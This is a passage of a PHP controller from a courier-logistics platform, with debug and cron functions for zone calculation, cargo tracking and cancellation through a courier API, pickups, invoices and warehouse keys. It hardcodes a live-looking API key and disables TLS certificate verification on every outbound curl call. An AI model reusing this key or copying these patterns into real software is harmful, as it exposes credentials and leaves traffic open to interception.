    // }

    function cargo_order_migrate($migrate = false)
    {
        return false;

        $this->load->library('orders_lib');
        $this->orders_lib->cargo_order_migrate($migrate);
    }

    function vikalp_test()
    {
        $this->load->library('channels/shopify');
        $order = $this->shopify->formatOrder($order = array());
    }

    function calculateZoneFranchise($origin = false, $destination = false)
    {
        $this->db->select('*');
        $this->db->where('pincode', $origin);
        $this->db->limit(1);
        $origin_data = $this->db->get('pincodes_zone_matrix')->row();

        $origin_city = $origin_data->city;
        $origin_state = $origin_data->state;
        $origin_billing_zone = $origin_data->billingzone;
        $origin_is_metro = $origin_data->is_metro;
        $origin_hubzonename = $origin_data->hubzonename;

        pr($origin_data);

        $this->db->select('*');
        $this->db->where('pincode', $destination);
        $this->db->limit(1);
        $destination_data = $this->db->get('pincodes_zone_matrix')->row();

        $destination_city = $destination_data->city;
        $destination_state = $destination_data->state;
        $destination_billing_zone = $destination_data->billingzone;
        $destination_is_metro = $destination_data->is_metro;
        $destination_hubzonename = $destination_data->hubzonename;

        pr($destination_data);

        if (strtolower($origin_city) == strtolower($destination_city)) {
            $zone_data = 'Z1: local';
        } elseif (($origin_city != $destination_city) && strtolower($origin_state) == strtolower($destination_state)) {
            $zone_data = 'Z2: Within state';
        } elseif (strtolower($origin_state) != strtolower($destination_state) && strtolower($origin_billing_zone) == strtolower($destination_billing_zone)) {
            if (strtolower($origin_billing_zone) == strtolower('NE/J&K/KL/AN') && strtolower($destination_billing_zone) == strtolower('NE/J&K/KL/AN')) {
                $zone_data = 'Z5: Special Destination';
            } else {
                $zone_data = 'Z3: Regional';
            }
        } elseif (strtolower($origin_city) != strtolower($destination_city) && ($origin_is_metro == 'Y' && $destination_is_metro == 'Y')) {
            $zone_data = 'Z4: metros';
        } elseif (strtolower($destination_state) == strtolower('JAMMU AND KASHMIR') || strtolower($destination_state) == strtolower('Kerala') || strtolower($destination_hubzonename) == strtolower('North East') || strtolower($destination_state) == strtolower('ANDAMAN AND NICOBAR')) {
            $zone_data = 'Z5: Special Destination';
        } elseif (strtolower($origin_state) != strtolower($destination_state) && strtolower($origin_billing_zone) != strtolower($destination_billing_zone)) {
            $zone_data = 'Z6: Rest Of India';
        }
        pr($zone_data, 1);
    }


    function trackOrder($awb = false)
    {
        // return json_decode('{"94543022011672":{"S4543022006199":{"history":[{"event_time":1644728304,"status_code":"IT","location":"DEL\/HUB-TSP - DELHI NCR","message":"InTransit","status":"InTransit","ship_status":"in transit"}],"pickup_time":1644728304},"S4543022034687":{"history":[{"event_time":1644728210,"status_code":"IT","location":"DEL\/HUB-TSP - DELHI NCR","message":"InTransit","status":"InTransit","ship_status":"in transit"}],"pickup_time":1644728210},"S4543022042698":{"history":[{"event_time":1644728323,"status_code":"IT","location":"DEL\/HUB-TSP - DELHI NCR","message":"InTransit","status":"InTransit","ship_status":"in transit"}],"pickup_time":1644728323},"S4543022080194":{"history":[{"event_time":1644728177,"status_code":"IT","location":"DEL\/HUB-TSP - DELHI NCR","message":"InTransit","status":"InTransit","ship_status":"in transit"}],"pickup_time":1644728177},"shipment_status":"in transit"}}', 1);

        if (!$awb)
            return false;

        $this->db->select('group_concat(DISTINCT mps_number) as mps_numbers');
        $this->db->where('order_type', 'cargo');
        $this->db->where('awb_number', $awb);
        $q = $this->db->get('order_mps');
        $mps_numbers = $q->row();



        if (empty($mps_numbers = $mps_numbers->mps_numbers))
            return false;
        // pr($awb);
        // pr($mps_numbers,1);
        $api_key = 'poLn7580fkg';


        $url = "http://tracing.xbees.in/NimbusService.svc/CargoShipmentTracking"; // New Live

        $data = array(
            'AWBNumber' => $awb,
            'Type' => 'Parent',
        );

        $data = json_encode($data);



        $curl = curl_init();
        curl_setopt($curl, CURLOPT_SSL_VERIFYHOST, 0);
        curl_setopt($curl, CURLOPT_SSL_VERIFYPEER, 0);
        curl_setopt_array($curl, array(
            CURLOPT_URL => $url,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_ENCODING => "",
            CURLOPT_MAXREDIRS => 10,
            CURLOPT_TIMEOUT => 30,
            CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
            CURLOPT_CUSTOMREQUEST => "POST",
            CURLOPT_POSTFIELDS => $data,
            CURLOPT_HTTPHEADER => array(
                "content-type: application/json",
                "XBKey: $api_key"
            ),
        ));

        $p_response = curl_exec($curl);
        $err = curl_error($curl);
        curl_close($curl);

        $p_response = json_decode($p_response);
        // pr($p_response,1);

        if (empty($p_response) || empty($p_response->CargoManifestDetails->ParentShipmentDetails)) {
            $this->error = !empty($p_response->ParentShipmentDetails->ReturnMessage) ? $p_response->ParentShipmentDetails->ReturnMessage : 'Internal Error';
            return false;
        }


        $data = array(
            'AWBNumber' => $mps_numbers,
            'Type' => 'MPS',
        );

        $data = json_encode($data);

        $curl = curl_init();
        curl_setopt($curl, CURLOPT_SSL_VERIFYHOST, 0);
        curl_setopt($curl, CURLOPT_SSL_VERIFYPEER, 0);
        curl_setopt_array($curl, array(
            CURLOPT_URL => $url,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_ENCODING => "",
            CURLOPT_MAXREDIRS => 10,
            CURLOPT_TIMEOUT => 30,
            CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
            CURLOPT_CUSTOMREQUEST => "POST",
            CURLOPT_POSTFIELDS => $data,
            CURLOPT_HTTPHEADER => array(
                "content-type: application/json",
                "XBKey: $api_key"
            ),
        ));

        $response = curl_exec($curl);
        $err = curl_error($curl);
        curl_close($curl);

        $response = json_decode($response);
        // pr($response,1);

        if (empty($response) || empty($response->CargoManifestDetails->ChildShipmentDetails)) {
            $this->error = !empty($response->CargoManifestDetails->ReturnMessage) ? $response->CargoManifestDetails->ReturnMessage : 'Internal Error';
            return false;
        }

        $return = array();
        if (!empty($shipment = $response->CargoManifestDetails->ChildShipmentDetails[0]->MPSAWBDetails)) {
            foreach ($shipment as $scan) {
                $history = array();
                $retn = array();

                $ship_status = $this->getShipStatus($scan->StatusCode);
                $his = array(
                    'event_time' => strtotime($scan->InScanDate),
                    'status_code' => $scan->StatusCode,
                    'location' => $scan->CurrentLocation,
                    'message' => $scan->Status,
                    'status' => $scan->Status,
                    'ship_status' => $ship_status,
                );

                $history[] = $his;

                $retn['history'] = $history;

                /*array_multisort(array_column($history, 'event_time'), SORT_DESC, $history);
                $retn['shipment_status'] = strtolower($history[0]['status']);*/

                if (!empty($scan->InScanDate))
                    $retn['pickup_time'] = strtotime($scan->InScanDate);

                if (!empty($scan->DeliveryDateTime))
                    $retn['delivered_time'] = strtotime($scan->DeliveryDateTime);

                if (!empty($scan->OFDDate)) {
                    $retn['ofd_attempt_1_date'] = strtotime($scan->OFDDate);
                    $retn['last_attempt_date'] = strtotime($scan->OFDDate);
                }

                if (!empty($scan->RTODate))
                    $retn['rto_mark_date'] = strtotime($scan->RTODate);

                if (!empty($scan->RTODeliveryDate))
                    $retn['rto_delivered_date'] = strtotime($scan->RTODeliveryDate);

                $return[$awb][$scan->ShippingId] = $retn;
            }

            $return[$awb]['shipment_status'] = !empty($p_response->CargoManifestDetails->ParentShipmentDetails[0]->StatusDetails[0]->StatusCode) ? $this->getShipStatus($p_response->CargoManifestDetails->ParentShipmentDetails[0]->StatusDetails[0]->StatusCode) : strtolower($history[0]['status']);
        }

        pr($return, 1);

        return $return;
    }

    function getShipStatus($status = false)
    {
        $status = strtolower($status);

        switch ($status) {
            case 'drc':
            case 'puc':
            case 'ofp':
            case 'pnd':
            case 'inscanpending':
                $ship_status = 'pending pickup';
                break;
            case 'pud':
            case 'pkd':
            case 'it':
            case 'rad':
            case 'lost':
            case 'std':
            case 'stg':
                $ship_status = 'in transit';
                break;
            case 'ofd':
                $ship_status = 'out for delivery';
                break;
            case 'ud':
                $ship_status = 'exception';
                break;
            case 'dlvd':
                $ship_status = 'delivered';
                break;
            case 'rton':
            case 'rto':
            case 'rao':
            case 'rto-it':
            case 'rto-ofd':
            case 'rto-stg':
            case 'rtu':
                $ship_status = 'rto in transit';
                break;
            case 'rtd':
                $ship_status = 'rto delivered';
                break;
            default:
                $ship_status = '';
        }

        return $ship_status;
    }


    function cancelAWB()
    {
        // if (!$awb)
        //     return false;
        // $api_key = 'poLn7580fkg';
        $data = array(
            'XBkey' => 'poLn7580fkg',
            'AWBNo' => '94758022063351',
            'UpdatedBy' => 'Rishabh'
        );

        $data = json_encode($data);

        // $url = "http://114.143.206.69:803/StandardForwardStagingService.svc/RTONotifyShipment"; // Demo
        $url = "http://tracing.xbees.in/NimbusService.svc/B2BCancellationCargoAWB"; // Live

        $curl = curl_init();
        curl_setopt($curl, CURLOPT_SSL_VERIFYHOST, 0);
        curl_setopt($curl, CURLOPT_SSL_VERIFYPEER, 0);
        curl_setopt_array($curl, array(
            CURLOPT_URL => $url,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_ENCODING => "",
            CURLOPT_MAXREDIRS => 10,
            CURLOPT_TIMEOUT => 30,
            CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
            CURLOPT_CUSTOMREQUEST => "POST",
            CURLOPT_POSTFIELDS => $data,
            CURLOPT_HTTPHEADER => array(
                "content-type: application/json",
            ),
        ));
        $response = curl_exec($curl);
        $err = curl_error($curl);
        curl_close($curl);

        $response = json_decode($response);
        pr($response, 1);
        return true;
    }

    public function delete_aggrement($user_id)
    {
        $singleuserdetail = $this->user_lib->sellerrecord($user_id);
        $delete_agg = array(
            'agreement_status' => '0',
            'agreement_url' => '',
            'seller_upload_agree' => '',
            'upload_aggreement_status' => '0',
        );
        $this->user_lib->sellerdeleteagg($delete_agg, $user_id);
        $status = array(
            'verified' => '0',
        );
        $a = $this->user_lib->statuschange($status, $user_id);
        if ($a == true) {
            echo "Company Details updated and Now seller has been shifted to process section.";
            die;
        } else {
            echo "Something Wrong please check to live database";
            die;
        }
    }

    public function delete_companyrecords($user_id)
    {
        $singleuserdetail = $this->user_lib->sellerrecord($user_id);
        $this->user_lib->sellerdeleteagg($user_id);
    }

    function track_shipment_api()
    {
        header('Content-Type: application/json; charset=utf-8');
        $this->load->library('form_validation');
        $input_json = $this->input->raw_input_stream;
        $input_data = json_decode($input_json, true);
        $this->form_validation->set_data($input_data);
        $this->form_validation->set_message('alpha_numeric_spaces', 'Only Characters, Numbers & Spaces are allowed in %s');

        $config = array(
            array(
                'field' => 'awb_number',
                'label' => 'AWB Number',
                'rules' => 'trim|required'
            ),
        );

        $this->form_validation->set_rules($config);

        if ($this->form_validation->run()) {
            $awb_number = $input_data['awb_number'];
            $this->load->library('shipping_lib');
            $shipment = $this->shipping_lib->getByAWB($awb_number);
            if (!$shipment) {
                $error = 'Please provide a valid AWB number';
                $res = ['response' => false, 'message' => $error];
                echo json_encode($res);
                exit;
            }

            if (in_array(strtolower($shipment->ship_status), array('cancelled', 'lost', 'damaged', 'pending pickup'))) {
                $error = 'Unable to cancel - current status: ' . $shipment->ship_status;
                $res = ['response' => false, 'message' => $error];
                echo json_encode($res);
                exit;
            }

            $this->load->library('user_lib');
            $user = $this->user_lib->getByID($shipment->user_id);

            if ($user->is_franchise == 'yes') {
                $this->load->library('tracking_lib');
                $tracking_history  =  $this->tracking_lib->getByAWB($awb_number);

                if (!empty($tracking_history)) {

                    $status_wise_logs = array();
                    foreach ($tracking_history as $th) {
                        $status_wise_logs[strtolower($th->ship_status)][] = (array)$th;
                    }

                    $res = ['response' => true, 'message' => 'Shipment track record found.', 'tracking_data' => $status_wise_logs];
                    echo json_encode($res);
                    exit;
                } else {
                    $res = ['response' => false, 'message' => 'No record found.'];
                    echo json_encode($res);
                    exit;
                }
            }
        } else {
            $errors = !empty(validation_errors()) ? validation_errors() : 'Invalid Request';
            $res = ['status' => false, 'message' => $errors];
            $this->response($res, 422);
        }
    }

    function pickup_post()
    {
        header('Content-Type: application/json; charset=utf-8');
        $this->load->library('form_validation');
        $input_json = $this->input->raw_input_stream;
        $input_data = json_decode($input_json, true);
        $this->form_validation->set_data($input_data);
        $this->form_validation->set_message('alpha_numeric_spaces', 'Only Characters, Numbers & Spaces are allowed in %s');

        $config = array(
            array(
                'field' => 'awb_numbers[]',
                'label' => 'AWB Numbers',
                'rules' => 'trim|required'
            ),
        );

        $this->form_validation->set_rules($config);

        if ($this->form_validation->run()) {
            $awb_numbers = array_map('trim', explode(',', $input_data['awb_numbers']));

            $this->load->library('shipping_lib');
            //get all shipments by shipment ids
            $shipments = $this->shipping_lib->getByAWBBulk($awb_numbers);

            // pr($shipments[0]->user_id,1);
            if (empty($shipments)) {
                $error = 'No shipment Found';
                $res = ['response' => false, 'message' => $error];
                echo json_encode($res);
                exit;
            }

            $this->load->library('user_lib');
            $user = $this->user_lib->getByID($shipments[0]->user_id);

            //get warehouse data
            $this->load->library('warehouse_lib');
            $warehouses = $this->warehouse_lib->getUserAllWarehouse($shipments[0]->user_id);


            if (empty($warehouses)) {
                $error = 'Warehouse Details Missing';
                $res = ['response' => false, 'message' => $error];
                echo json_encode($res);
                exit;
            }

            $warehouse_array = array();
            foreach ($warehouses as $warehouse) {
                $warehouse_array[$warehouse->id] = $warehouse;
                if ($warehouse->is_default)
                    $warehouse_array['default'] = $warehouse;
            }


            $courier_count = array();
            foreach ($shipments as $shipment) {
                if (in_array($shipment->ship_status, array('booked', 'pending pickup')))
                    $courier_count[$shipment->courier_id][$shipment->warehouse_id][] = $shipment->id;
            }

            if (empty($courier_count)) {
                $error = 'No Shipments Found For Pickup';
                $res = ['response' => false, 'message' => $error];
                echo json_encode($res);
                exit;
            }

            $pickup_id = array();
            foreach ($courier_count as $c_key => $c_ount) {
                foreach ($c_ount as $warehouse_key => $warehouse_value) {
                    //mark shipments for this courier as pending pickup
                    $this->shipping_lib->markPickupRequested($courier_count[$c_key][$warehouse_key]);
                    //save pickup info in DB
                    $this->load->library('pickups_lib');
                    $pickup_info = array(
                        'user_id' => $shipment->user_id,
                        'courier_id' => $c_key,
                        'pickup_number' => 'N/A',
                        //'shipment_ids' => implode(',', $courier_count[$c_key][$warehouse_key]),
                        'warehouse_id' => $warehouse_key,
                    );
                    $pickup_id = $this->pickups_lib->insert($pickup_info);

                    foreach ($courier_count[$c_key][$warehouse_key] as $shipment_id) {
                        $pickup_data = array(
                            'user_id' => $shipment->user_id,
                            'pickup_id' => $pickup_id,
                            'shipment_id' => $shipment_id
                        );
                        $this->CI->pickups_lib->insert_pickup_data($pickup_data);
                    }
                }
            }

            if (empty($pickup_id)) {
                $error = $this->shipping_lib->get_error();
                $res = ['response' => false, 'message' => $error];
                echo json_encode($res);
                exit;
            }

            // now generate manifest for all these shipments
            $this->load->library('pickups_lib');

            $manifest = $this->pickups_lib->download_manifest($pickup_id, $shipment->user_id);

            $res = ['response' => true, 'data' => $manifest];
            echo json_encode($res);
            exit;
        } else {
            $errors = !empty(validation_errors()) ? validation_errors() : 'Invalid Request';
            $res = ['status' => false, 'message' => $errors];
            $this->response($res, 422);
        }
    }
    function request_my_contarct($user_id = false)
    {
        if (!$user_id)
            return false;

        $this->load->library('mycontarct_lib');
        $api = new mycontarct_lib();
        $api->request_mycontract($user_id);
    }

    function stamp_paper_my_contarct($user_id = false)
    {

        if (!$user_id)
            return false;

        $this->load->library('mycontarct_lib');
        $api = new mycontarct_lib();
        $api->get_stamp_paper_mycontract($user_id);



        // do_action('stamp.generate_stamp', $user_id);
    }
    function requet_singing_my_contarct($user_id = false)
    {
        if (!$user_id)
            return false;

        $this->load->library('mycontarct_lib');
        $api = new mycontarct_lib();
        $api->get_request_singing_mycontract($user_id);
    }

    function get_signatory($user_id = false)
    {
        if (!$user_id)
            return false;

        $this->load->library('mycontarct_lib');
        $api = new mycontarct_lib();
        $api->get_signatory($user_id);
    }


    function bulk_stamp_paper_my_contarct()
    {
        $this->load->library('mycontarct_lib');
        $api = new mycontarct_lib();
        $api->bulk_stamp_paper_mycontract();
    }

    function bulk_get_signatory()
    {
        $this->load->library('mycontarct_lib');
        $api = new mycontarct_lib();
        $api->bulk_get_signatory();
    }


    function bulk_singing_mycontract()
    {
        $this->load->library('mycontarct_lib');
        $api = new mycontarct_lib();
        $api->bulk_request_singing_mycontract();
    }

    function create_invoice_user($user_id = false, $invoice_id = false)
    {
        if (!$user_id)
            return false;
        $this->load->library('generate_invoice');
        $invoice = new Generate_invoice(array('user_id' => $user_id));
        $invoice->create_pdf_invoice($invoice_id);
    }

    // cron file create below 3k awb

    function cronBelow3KAwbNumberGenerated()
    {

        $this->load->library('admin/franchise_lib');
        $checkAwbLists = $this->franchise_lib->autoCheckAwbNumberLess3k();
        //   pr($checkAwbLists); die;
        if (!$checkAwbLists)
            return false;

        foreach ($checkAwbLists as $checkAwbList) {
            // $this->franchise_lib->generateNewBatchID($checkAwbList->courier_id); 
            // $this->franchise_lib->generateFranchiseNewAwb($checkAwbList->courier_id);
            do_action('newawbbatch.create', $checkAwbList->courier_id);
            // do_action('newbatchawb.create',$checkAwbList->courier_id);
        }
    }

    //  TAT function start 

    function invoice_block_status()
    {

        $this->load->library('invoice_lib');
        //get all shipments by shipment ids
        $shipments = $this->invoice_lib->getUserListLastMonthInvoice();
    }

    // invoice amount update 

    function invoice_amount_update($user_id = false)
    {

        $this->load->library('invoice_lib');
        //get all shipments by shipment ids
        $shipments = $this->invoice_lib->getUserListLastMayMonthInvoiceInvoiceAmountTotal($user_id);
    }


    function generatedBatchIdByCourierId()
    {
        $this->load->library('admin/franchise_lib');
        $courier_id     =  16;

        if (!$courier_id)
            return false;

        //$this->franchise_lib->generateNewBatchID($courier_id);

        do_action('newawbbatch.create', $courier_id);
    }

    function generatedAwbSeries()
    {
        $this->load->library('admin/franchise_lib');
        $courier_id     =   16;

        if (!$courier_id)
            return false;

        $this->franchise_lib->generateFranchiseNewAwb($courier_id);
        do_action('newbatchawb.create', $courier_id);
    }



    // bulk upload fr 
    function bulkShipFrOrder($shipment_id, $order_id)
    {
        if (!$shipment_id && !$order_id)
            return false;

        $this->load->library('orders_lib');
        $this->orders_lib->fr_bulk_order_ship_rmq($shipment_id, $order_id);
    }

    // state wise create invoice
    function state_wise_create_invoice($user_id = false)
    {
        $this->load->library('admin/user_lib');
        $sellers = $this->user_lib->getUserListForFranchiseInvoice($user_id);
       
        foreach ($sellers as $seller) {

            $invoice = new State_wise_generate_invoice(array('user_id' => $seller->id));
            $invoice->generateInvoiceForUser();

            // do_action('invoice.fr_generate', $seller->id);
        }
    }

    function autoAcceptWeightDisputesWithShipId($shipment_id = false)
    {
        $this->load->library('weight_lib');
        $this->load->library('admin/apply_weight');

        if (!empty($shipment_id)) {
            // echo $shipment_id;
            $apply_weight = new Apply_weight();
            $apply_weight->setShipmentID($shipment_id);
            $apply_weight->setWonBy('courier');
            $apply_weight->applyAndSavePendingWeightCharges();
        }
    }

    function testmysql()
    {
        $this->benchmark->mark('code_start');
        $this->db->select('*');
        $this->db->where('id', '574');
        $this->db->from('users');
        $q = $this->db->get();
        $this->benchmark->mark('code_end');

        echo 'time1:' . $this->benchmark->elapsed_time('code_start', 'code_end') . '<br/>';

        $this->benchmark->mark('awb_connecton_start');

        $this->tracking_db = $this->load->database('awb_tracking', TRUE);
        $this->benchmark->mark('awb_connecton_end');

        echo 'time for AWB connection:' . $this->benchmark->elapsed_time('awb_connecton_start', 'awb_connecton_end') . '<br/>';

        $this->tracking_db->select('*');
        $this->tracking_db->where('awb_number', 'NMBC0013602963');
        $this->tracking_db->from('awb_tracking');
        $q = $this->tracking_db->get();

        $this->benchmark->mark('awb_record_received');

        echo 'time for AWB Record:' . $this->benchmark->elapsed_time('awb_connecton_start', 'awb_record_received') . '<br/>';
    }

    function cancelShipmentAfterError($shipment_id = false)
    {
        $this->db->select('id, courier_id, order_id');

        // $courier_ids = array ('1', '2', '3', '4', '5', '6');

        if ($shipment_id){
            $this->db->where('id', $shipment_id); 
        }
          
        $this->db->where_in('ship_status', 'new');
        $this->db->where('order_type', 'ecom');
        // $this->db->where_in('courier_id', $courier_ids);
        $this->db->where('created >', strtotime('-1 days midnight'));

        $this->db->order_by('created', 'desc');
        $q = $this->db->get('order_shipping');

        // echo $this->db->last_query();die;

        $shipments = $q->result();
        if (!empty($shipments)) {
            $this->load->library('shipping_lib');
            $this->load->library('orders_lib');

            foreach ($shipments as $shipment) {
            //update shipment
                $update = array(
                    'ship_status' => 'cancelled'
                );
                $this->shipping_lib->update($shipment->id, $update);

                echo "Shipment ID @@  ".$shipment->id;
                //update order
                $order = $this->orders_lib->getByID($shipment->order_id);

                $update_order = array(
                    'fulfillment_status' => 'new',
                );
                $this->orders_lib->update($order->id, $update_order);
            }
        }
        
    }


    function courier_tracking($awb_number = false, $rto_tracking = false)
    {
        if (!$awb_number)
            return false;

        define('print_tracking', 'yes');

        $this->load->library('shipping_lib');
        $shipment = $this->shipping_lib->getByAWB($awb_number);
        if (empty($shipment))
            die('shipment not found');

        $this->shipping_lib->getTrackingHistoryLive($shipment->id, $rto_tracking);
    }
    function calculateZoneEcom($origin = false, $destination = false)
    {
    
        // $origin = $this->origin;
        // $destination = $this->destination;
        if (!$origin || !$destination)
            return false;

        if (!is_numeric($origin) || strlen($origin) != 6)
            return false;

        if (!is_numeric($destination) || strlen($destination) != 6)
            return false;

        $this->db->select('*');
        $this->db->where('pincode', $origin);
        $this->db->limit(1);
        $origin_data = $this->db->get('ecom_zone_matrix')->row();
        pr($origin_data);
        if (empty($origin_data))
            return false;

        $origin_city = $origin_data->city;
        $origin_state = $origin_data->state;
        $origin_billing_zone = $origin_data->billingzone;
        $origin_is_metro = $origin_data->is_metro;
        $origin_hubzonename = $origin_data->hubzonename;

      
        $this->db->select('*');
        $this->db->where('pincode', $destination);
        $this->db->limit(1);
        $destination_data = $this->db->get('ecom_zone_matrix')->row();
        pr($destination_data);
        if (empty($destination_data))
            return false;

        $destination_city = $destination_data->city;
        $destination_state = $destination_data->state;
        $destination_billing_zone = $destination_data->billingzone;
        $destination_is_metro = $destination_data->is_metro;
        $destination_hubzonename = $destination_data->hubzonename;

        if (strtolower($origin_city) == strtolower($destination_city)) {
            $zone_data = 'WITHIN CITY - z1';
        } elseif (($origin_city != $destination_city) && strtolower($origin_state) == strtolower($destination_state)) {
            $zone_data = 'WITHIN STATE - z2';
        } elseif (strtolower($origin_state) != strtolower($destination_state) && strtolower($origin_billing_zone) == strtolower($destination_billing_zone)) {
            if (strtolower($origin_billing_zone) == strtolower('NE/J&K/KL/AN') && strtolower($destination_billing_zone) == strtolower('NE/J&K/KL/AN')) {
                $zone_data = 'NE, J&K, KL, AN- z5';
            } else {
                $zone_data = 'REGIONAL - z3';
            }
        } elseif (strtolower($origin_city) != strtolower($destination_city) && ($origin_is_metro == 'Y' && $destination_is_metro == 'Y')) {
            $zone_data = 'METRO TO METRO - z4';
        }
        elseif (strtolower($destination_state) == strtolower('JAMMU AND KASHMIR') || strtolower($destination_state) == strtolower('Kerala') || strtolower($destination_hubzonename) == strtolower('North East') || strtolower($destination_state) == strtolower('ANDAMAN AND NICOBAR') )
        {
            //  change this condition 
            $zone_data = 'NE, J&K, KL, AN - z5';
        }
        // elseif (strtolower($origin_billing_zone) == strtolower('AN') || strtolower($destination_billing_zone) == strtolower('AN')) {
        //     $zone_data = 'NE, J&K, KL, AN - z5';

        // }
        elseif (strtolower($origin_state) != strtolower($destination_state) && strtolower($origin_billing_zone) != strtolower($destination_billing_zone)) {
            $zone_data = 'REST OF INDIA - z6';

        }

        echo "---zone---".$zone_data; die();
       // return $zone_data;


    }


    function addCarrier($channel_id)
    {
        $config=array("channel_id"=>$channel_id);
        $this->load->library('channels/amazon',$config);
         $this->amazon->addCarrier($channel_id);

    }


      // insert pickups to pick data
      function pickup_insert_data()
      {
          $this->load->library('orders_lib');
          $pickupDatas = $this->orders_lib->getPickupDataComma();

        // pr( $pickupDatas, 1);
          if (!$pickupDatas)
              return false;
  
          echo '<pre>' . count($pickupDatas);
  
          $insertArr = array();
          foreach ($pickupDatas as $pickupData) {
              if (!$pickupData->shipment_ids)
                  return false;
  
              $ship_ids = explode(',', $pickupData->shipment_ids);
  
              foreach ($ship_ids as $ship_id) {
                  if (!$ship_id)
                      return false;
  
                  $insertArr[] = array(
                      'user_id' => $pickupData->user_id,
                      'pickup_id' => $pickupData->id,
                      'shipment_id' => $ship_id,
                      'pickup_done' => $pickupData->pickup_done
                  );
              }
  
              $this->db->where('id', $pickupData->id);
              $this->db->set(array('is_process' => 1));
              $this->db->update('pickups');
          }
  
          if (!$insertArr)
              return false;
  
          echo '<pre>' . count($insertArr);
  
          // pr($insertArr, 1);
          $this->orders_lib->insertPickupData($insertArr);
          echo '<pre>Success';
      }


      function pickup_test(){
        $user_id = 6046;
        $shipment_id = 1073936;
        $this->load->library('pickups_lib');
        $this->pickups_lib->markPickedUP($shipment_id, $user_id);
    }

    function mark_fulfill($shipment_id = false)
    {
        $this->load->library('shipping_lib');
        if ($shipment_id)
        {           
            $this->shipping_lib->markChannelOrderFulfillNew($shipment_id);
            exit('--DONE--');
        }

        $records = $this->shipping_lib->getFulfillData(25000);
        if (!empty($records)) {
            echo count($records);
            foreach ($records as $record) {
                do_action('shipping.fullfillNew', $record->id);
            }
        }
    }


    function shipment_track_new($limit = false)
    {

        $this->load->library('shipping_lib');
        $filter = array(
            'status_not_in' => array(
                'delivered',
                'new',
                'cancelled',
                'lost',
                'damaged',
                'rto'
            )
        );

        if(!$limit)        
        $limit = 2000;

        $shipments = $this->shipping_lib->trackOrdersFwd($filter, $limit);
        if (!empty($shipments)) {
            echo count($shipments);
            foreach ($shipments as $shipment) {
                do_action('shipping.track', $shipment->id);
            }
        }
       
    }

    // delete cargo awb count above 30000

    function deleteCargoAwbNumberByCourierId($courier_id = false)
    {

        $this->load->library('admin/franchise_lib');
        $checkAwbLists = $this->franchise_lib->GetCargoAwbCount($courier_id);

        if (!$checkAwbLists)
            return false;

        foreach ($checkAwbLists as $checkAwbList) {
          echo "total ->". $checkAwbList->total;
           echo "courier id ->". $checkAwbList->courier_id;

           $response =  $this->franchise_lib->delete_awb($checkAwbList->courier_id);
           if ($response){
              do_action('newcargoawbbatch.create',$checkAwbList->courier_id);
           }
            
        }
    }

    // delete franchise awb count above 30000

    function deleteFranchiseAwbNumberByCourierId($courier_id = false)
    {

        $this->load->library('admin/franchise_lib');
        $checkAwbLists = $this->franchise_lib->GetFranchiseAwbCount($courier_id);

        if (!$checkAwbLists)
            return false;

        foreach ($checkAwbLists as $checkAwbList) {
          echo "total ->". $checkAwbList->total;
           echo "courier id ->". $checkAwbList->courier_id;

           $response =  $this->franchise_lib->delete_fr_awb($checkAwbList->courier_id);
           if ($response){
                do_action('newawbbatch.create',$checkAwbList->courier_id);
           }
            
        }
    }

    //function for generate unique warehouse key
function generatewarehousekey()
{
    $this->load->library('warehouse_lib');
    $allwarehouse=$this->warehouse_lib->getAllWarehouse();
   
    foreach ($allwarehouse as $allwarehouseList) {
    if(empty($allwarehouseList->warehouse_all_details))
    {
    $warehouse_c = md5(url_title(trim(strtolower($allwarehouseList->name)) . "" . trim(strtolower($allwarehouseList->address_1)) . "" . trim(strtolower($allwarehouseList->city)) . "" . trim(strtolower($allwarehouseList->state)) . "" . trim($allwarehouseList->zip) . "" . trim($allwarehouseList->phone)));

    $save=array('warehouse_all_details'=>$warehouse_c);
    $this->warehouse_lib->update($allwarehouseList->id, $save);
    echo "ID: ".$allwarehouseList->id."successfully Updated"."<br>";
    }
    else{
        echo "ID: ".$allwarehouseList->id."Allready Updated"."<br>";  
    }
    }
   

}

function generatecustomerkey()
{
    $this->load->library('customer_lib');
    $allcustomer=$this->customer_lib->getAllUsers();
   
    foreach ($allcustomer as $allcustomerList) {
    if(empty($allcustomerList->customer_all_details))
    {
        
    $cus_c = md5(url_title(trim(strtolower($allcustomerList->fname)) . "" . trim(strtolower($allcustomerList->address)) . "" . trim(strtolower($allcustomerList->city)) . "" . trim(strtolower($allcustomerList->state)) . "" . trim($allcustomerList->pincode) . "" . trim($allcustomerList->phone)));

    $save=array('customer_all_details'=>$cus_c);
    $this->customer_lib->update($allcustomerList->id, $save);
    echo "ID: ".$allcustomerList->id."successfully Updated"."<br>";
    }
    else{
        echo "ID: ".$allcustomerList->id."Allready Updated"."<br>";  
    }
    }
   

}
   

function generateDefaultWarehouse()
    {
        $this->load->library('warehouse_lib');

        $allcustomer = $this->warehouse_lib->getAllWarehouseIsFranchiseCount();
        // pr($allcustomer,1);
        foreach ($allcustomer as $wharehouseId) {

            $warehouseD = $this->warehouse_lib->getAllWarehouseIsFranchise($wharehouseId->user_id);
            foreach ($warehouseD as $warehouse) {

                $companyDetail = $this->warehouse_lib->getCompanyDetails($wharehouseId->user_id);

                if (!$companyDetail)
                    return false;


                $com_c = md5(url_title(trim(strtolower($companyDetail->company_name)) . "" . trim(strtolower($companyDetail->cmp_address)) . "" . trim(strtolower($companyDetail->cmp_city)) . "" . trim(strtolower($companyDetail->cmp_state)) . "" . trim($companyDetail->cmp_pincode) . "" . trim($companyDetail->cmp_office_phone)));

                echo $com_c .'====='.$warehouse->warehouse_all_details;
                if($com_c == $warehouse->warehouse_all_details){
                        echo"hi";
                        $data1 = array('is_default' => '0');
                        $data = array('is_default' => '1'); 
            
                    $this->warehouse_lib->updatebyuserId($warehouse->user_id, $data1);
                    $this->warehouse_lib->update($warehouse->id, $data);
                }
               


            }

        }
         // pr($data, 1);
    }

function updatecustid_in_warehouse()
{
    
    $this->load->library('warehouse_lib');
    $warehouselist=$this->warehouse_lib->getAllcustmapwarehouse();
    // pr($warehouselist);
    // die();
    // if(empty($warehouselist))
    // {
        
    //        $new_warehouse_id = $this->warehouse_lib->create($warehouse_data);
    //        $save=array('warehouse_id'=>$new_warehouse_id);
    //        $this->customer_lib->update($allcustomerList->id, $save);
